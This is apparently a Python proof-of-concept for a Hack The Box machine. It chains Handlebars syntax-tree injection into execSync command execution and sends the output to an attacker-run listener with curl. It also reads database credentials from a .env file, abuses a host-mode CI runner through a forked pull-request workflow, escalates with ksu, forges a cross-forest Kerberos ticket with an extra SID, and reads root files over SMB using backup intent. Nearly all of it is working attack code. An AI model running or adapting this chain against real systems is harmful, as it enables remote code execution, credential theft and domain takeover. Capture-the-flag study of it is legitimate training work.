#!/usr/bin/env python3
"""DarkZeroReturns (HTB) proof of concept.

The estate has three moving parts, and the phases follow the chain in the order
the exercise used them:

  recon    resolve the vhost in the client and fingerprint the edge service
  ast      build a Handlebars syntax tree with the library's own parser, poison
           the numeric literal, and post it to the character editor
  cmd      run one command as the application account and collect its output
           through a listener (the account is nologin, so there is no shell)
  creds    read the application database through the same execution primitive
  grid     print the workflow that turns a fork and a review comment into a job
           on the host-mode runner (the user flag lives in that job's home)
  ksu      print the directory entry and command that local root needs
  forge    forge a local ticket carrying the other forest's group, then collect
           the referrals from the local KDC
  read     open the target file with backup intent over SMB

Nothing here hardcodes a credential, a token or a flag. Passwords come from the
command line, from the environment, or from the credential store you recovered.

Authorized lab use only.

Examples
--------
python3 darkzeroreturns-poc.py recon --target 10.10.10.10
python3 darkzeroreturns-poc.py ast --target 10.10.10.10 --char 16 \\
    --email me@lab.htb --password '<app account>' --cmd 'id'
python3 darkzeroreturns-poc.py cmd --target 10.10.10.10 --char 16 \\
    --email me@lab.htb --password '<app account>' --lhost 10.10.14.2 \\
    --listen --cmd 'cat /home/<app>/.env'
python3 darkzeroreturns-poc.py grid
python3 darkzeroreturns-poc.py ksu --realm DARKZERO.EXT
python3 darkzeroreturns-poc.py forge --krbtgt-aes '<krbtgt aes256>' \\
    --domain-sid S-1-5-21-0-0-0 --local-realm darkzero.ext \\
    --extra-sid S-1-5-21-0-0-0-1603 --other-realm DARKZERO.HTB \\
    --target-dc dc01.other.htb
python3 darkzeroreturns-poc.py read --target-dc dc01.other.htb --dc-ip 10.10.10.10 \\
    --path 'Users\\Administrator\\Desktop\\root.txt'
"""

import argparse
import base64
import http.cookiejar
import http.server
import json
import os
import re
import subprocess
import sys
import threading
import urllib.error
import urllib.parse
import urllib.request

VHOST = "dzcampaigns.htb"
USER_FLAG_PATH = "/home/svc-runner/user.txt"


# --------------------------------------------------------------- transport


class Client:
    """Cookie aware client that addresses the host by IP and the vhost by name."""

    def __init__(self, target, vhost=VHOST, jar_path=None):
        self.target = target
        self.vhost = vhost
        self.jar = http.cookiejar.MozillaCookieJar(jar_path or os.path.join(os.getcwd(), ".dzcookies"))
        try:
            self.jar.load(ignore_discard=True, ignore_expires=True)
        except Exception:  # noqa: BLE001 - a missing jar is normal on first run
            pass

    def request(self, method, path, data=None, content_type=None, timeout=120):
        body = data.encode() if isinstance(data, str) else data
        req = urllib.request.Request(f"http://{self.target}{path}", data=body, method=method)
        req.add_header("Host", self.vhost)
        if body and content_type:
            req.add_header("Content-Type", content_type)
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.jar))
        try:
            with opener.open(req, timeout=timeout) as resp:
                payload, status = resp.read().decode("utf-8", "replace"), resp.status
        except urllib.error.HTTPError as exc:
            payload, status = exc.read().decode("utf-8", "replace"), exc.code
        except Exception as exc:  # noqa: BLE001 - lab script, surface the reason
            return 0, f"error: {exc}"
        self.jar.save(ignore_discard=True, ignore_expires=True)
        return status, payload

    def csrf(self, path):
        _, html = self.request("GET", path)
        match = re.search(r'name="_csrf"\s+value="([^"]+)"', html)
        return match.group(1) if match else ""

    def login(self, email, password):
        status, body = self.request(
            "POST", "/login",
            urllib.parse.urlencode({"_csrf": self.csrf("/login"),
                                    "email": email, "password": password}),
            "application/x-www-form-urlencoded")
        if status in (301, 302, 303) or "dashboard" in body:
            return True
        print(f"[-] login returned {status}; check the credentials", flush=True)
        return False


# --------------------------------------------------------------- phases


def phase_recon(args):
    client = Client(args.target, args.vhost)
    status, html = client.request("GET", "/")
    title = re.search(r"<title>([^<]+)</title>", html, re.I)
    print(f"[{status}] {args.vhost} title={title.group(1).strip() if title else '?'}")
    for path, form in (("/login", "email, password"), ("/register", "email, password, username")):
        code, body = client.request("GET", path)
        print(f"[{code}] {path} (form fields: {form}, csrf={'yes' if '_csrf' in body else 'no'})")


def build_tree(missing_hint=True):
    """Produce a real tree with the library's own parser, then poison one field."""
    try:
        out = subprocess.run(
            ["node", "-e",
             "const h=require('handlebars');process.stdout.write(JSON.stringify(h.parse('{{a 1}}')))"],
            capture_output=True, text=True, check=True, timeout=60)
        return json.loads(out.stdout)
    except Exception as exc:  # noqa: BLE001
        if missing_hint:
            sys.exit(f"node with handlebars is required to generate the base tree: {exc}")
        raise


def post_payload(client, char_id, tree):
    payload = {
        "name": "ProbeOne",
        "race": "Elf",
        "class": "Rogue",
        "backstory": "probe",
        "campaign_message": tree,
        "_csrf": client.csrf("/dashboard"),
    }
    return client.request("POST", f"/character/{char_id}", json.dumps(payload).encode(),
                          "application/json")


def poisoned_tree(js_expression):
    tree = build_tree()
    tree["body"][0]["params"][0]["value"] = f"1,{js_expression}"
    return tree


def shell_term(expression):
    """Wrap a shell command in the child_process call the primitive can reach."""
    inner = expression.replace("\\", "\\\\").replace('"', '\\"')
    return ("process.mainModule.require('child_process')"
            f'.execSync("{inner}").toString()')


def phase_ast(args):
    client = Client(args.target, args.vhost)
    if args.email and args.password:
        client.login(args.email, args.password)
    tree = poisoned_tree(shell_term(args.cmd))
    status, body = post_payload(client, args.char, tree)
    threw = "error-box" in body
    print(f"[{status}] posted, {len(body)} bytes"
          f"{' (compile threw after evaluation, the command still ran)' if threw else ''}")
    print("[i] confirm out of band: an error page is not a failed payload")


def phase_cmd(args):
    """One command, output collected over the listener, because there is no shell."""
    if args.listen:
        body_file = os.path.join(os.getcwd(), "cmd_out.b64")
        start_listener(args.lhost, args.lport, body_file)
    client = Client(args.target, args.vhost)
    if args.email and args.password:
        client.login(args.email, args.password)
    inner = (f"({args.cmd}) 2>&1 | base64 -w0 | "
             f"curl -s -m 20 -X POST --data-binary @- http://{args.lhost}:{args.lport}/out")
    tree = poisoned_tree(shell_term(inner))
    status, _ = post_payload(client, args.char, tree)
    print(f"[{status}] command queued; wait for the listener to report bytes")


def start_listener(host, port, out_path):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):  # noqa: N802 - stdlib naming
            length = int(self.headers.get("Content-Length", "0"))
            data = self.rfile.read(length)
            with open(out_path, "ab") as fh:
                fh.write(data + b"\n")
            try:
                print("[+] output:\n" + base64.b64decode(data).decode("utf-8", "replace"), flush=True)
            except Exception:  # noqa: BLE001
                print("[+] raw bytes:", data[:200], flush=True)
            self.send_response(200)
            self.end_headers()

        def log_message(self, *a):  # silence the default access log
            return

    server = http.server.HTTPServer((host, port), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    print(f"[i] listener on {host}:{port}, writing {out_path}")


def phase_creds(args):
    """Same primitive, but reading the database the application trusts."""
    query = args.query
    cmd = (f"mysql -u \"$(grep -oP '(?<=DB_USER=).*' {args.home}/.env)\" "
           f"-p\"$(grep -oP '(?<=DB_PASS=).*' {args.home}/.env)\" "
           f"-N -e \"{query}\" $(grep -oP '(?<=DB_NAME=).*' {args.home}/.env)")
    args.cmd = cmd
    phase_cmd(args)


WORKFLOW = """\
name: review
on: pull_request_review_comment
jobs:
  probe:
    runs-on: ubuntu
    steps:
      - name: collect
        run: |
          id
          cat /home/svc-runner/user.txt
"""


def phase_grid(args):
    print("[i] the runner is registered in host mode, so the job is a shell on the")
    print("[i] domain joined edge host rather than a container.")
    print("\n--- .gitea/workflows/review.yml (push to a fork) ---\n")
    print(WORKFLOW)
    print("--- trigger ---")
    print("1. fork the repository, add the workflow to the fork")
    print("2. open a pull request from the fork to the upstream default branch")
    print("3. submit a review comment on that pull request")
    print("4. read the job log; a fresh pull request is needed to fire it again")
    print(f"[i] the user flag lives at {USER_FLAG_PATH}")


def phase_ksu(args):
    ldif = (f"dn: CN=root,OU=GiteaMigration,DC=darkzero,DC=ext\n"
            f"changetype: add\n"
            f"objectClass: top\nobjectClass: person\nobjectClass: organizationalPerson\n"
            f"objectClass: user\n"
            f"cn: root\n"
            f"sAMAccountName: root\n"
            f"userPrincipalName: root@{args.realm}\n"
            f"displayName: root\n"
            f"userAccountControl: 512\n")
    print("--- delegation: the runner creates an object in the OU it can write to ---\n")
    print(ldif)
    print("--- then, as that identity on the host ---")
    print("export KRB5CCNAME=<ticket for the new principal>")
    print("printf 'id; cat /root/root.txt\\n' | ksu root -n root@%s" % args.realm)
    print("[i] MIT ksu maps a principal name onto the local account of the same name")
    print("[i] the -e form fails to resolve its command on this build; pipe instead")


def phase_forge(args):
    """Forge only the local ticket and let the local KDC cut the referral."""
    if not args.krbtgt_aes:
        sys.exit("forge needs --krbtgt-aes (the replicated krbtgt AES256 key)")
    forge = ["impacket-ticketer.py", "-aesKey", args.krbtgt_aes,
             "-domain-sid", args.domain_sid, "-domain", args.local_realm,
             "-extra-sid", args.extra_sid, args.principal]
    print("[*] " + " ".join(forge[:4]) + " ...")
    print("[i] RC4 forging fails on this estate (KDC_ERR_ETYPE_NOSUPP); account AES")
    print("[i] keys fail too (KRB_AP_ERR_BAD_INTEGRITY, trust keys are salted per")
    print("[i] domain). Only the local krbtgt key is usable, and the referral must")
    print("[i] come from the KDC that owns the trust:")
    print(f"    getST.py -spn krbtgt/{args.other_realm} -k -no-pass {args.local_realm}/{args.principal}")
    print(f"    getST.py -spn cifs/{args.target_dc} -dc-ip {args.dc_ip} -k -no-pass "
          f"{args.local_realm}/{args.principal}")


def phase_read(args):
    sys.path.insert(0, args.impacket or ".")
    from impacket.smbconnection import SMBConnection  # noqa: PLC0415

    FILE_OPEN_FOR_BACKUP_INTENT = 0x00004000
    FILE_NON_DIRECTORY_FILE = 0x00000040

    smb = SMBConnection(args.target_dc, args.dc_ip, sess_port=445, timeout=90)
    smb.kerberosLogin(args.principal, "", domain=args.local_realm,
                      kdcHost=args.dc_ip, useCache=True)
    tree = smb.connectTree("C$")
    fid = smb.openFile(tree, args.path,
                       desiredAccess=0x00120089,
                       creationOption=FILE_OPEN_FOR_BACKUP_INTENT | FILE_NON_DIRECTORY_FILE)
    data, offset = b"", 0
    while True:
        chunk = smb.readFile(tree, fid, offset, 65536)
        if not chunk:
            break
        data += chunk
        offset += len(chunk)
    smb.closeFile(tree, fid)
    print(f"[+] {len(data)} bytes")
    print(data.decode("utf-8", "replace"))


# --------------------------------------------------------------- cli


def main():
    parser = argparse.ArgumentParser(description="DarkZeroReturns (HTB) proof of concept")
    parser.add_argument("phase", choices=["recon", "ast", "cmd", "creds", "grid", "ksu", "forge", "read"])
    parser.add_argument("--target", help="edge host address")
    parser.add_argument("--vhost", default=VHOST)
    parser.add_argument("--email", help="application account email")
    parser.add_argument("--password", help="application account password")
    parser.add_argument("--char", default="16", help="character id to edit")
    parser.add_argument("--cmd", help="command to run as the application account")
    parser.add_argument("--query", default="SELECT username, email FROM users", help="creds phase query")
    parser.add_argument("--home", default="/home/darkzero", help="application account home")
    parser.add_argument("--lhost", default="127.0.0.1", help="listener address for returned output")
    parser.add_argument("--lport", type=int, default=9003)
    parser.add_argument("--listen", action="store_true", help="start the output listener")
    parser.add_argument("--realm", default="DARKZERO.EXT")
    parser.add_argument("--krbtgt-aes", help="replicated krbtgt AES256 key of the home realm")
    parser.add_argument("--domain-sid", help="home realm domain SID")
    parser.add_argument("--local-realm", default="darkzero.ext")
    parser.add_argument("--other-realm", default="DARKZERO.HTB")
    parser.add_argument("--extra-sid", help="target forest group SID placed in the PAC")
    parser.add_argument("--principal", default="administrator")
    parser.add_argument("--target-dc", help="target forest domain controller")
    parser.add_argument("--dc-ip", help="address of the target domain controller")
    parser.add_argument("--path", default="Users\\Administrator\\Desktop\\root.txt")
    parser.add_argument("--impacket", help="path to an impacket checkout")
    args = parser.parse_args()

    phases = {"recon": phase_recon, "ast": phase_ast, "cmd": phase_cmd, "creds": phase_creds,
              "grid": phase_grid, "ksu": phase_ksu, "forge": phase_forge, "read": phase_read}
    if args.phase in ("ast", "cmd", "creds", "recon") and not args.target:
        parser.error(f"{args.phase} needs --target")
    if args.phase == "cmd" and not args.cmd:
        parser.error("cmd needs --cmd")
    phases[args.phase](args)


if __name__ == "__main__":
    main()
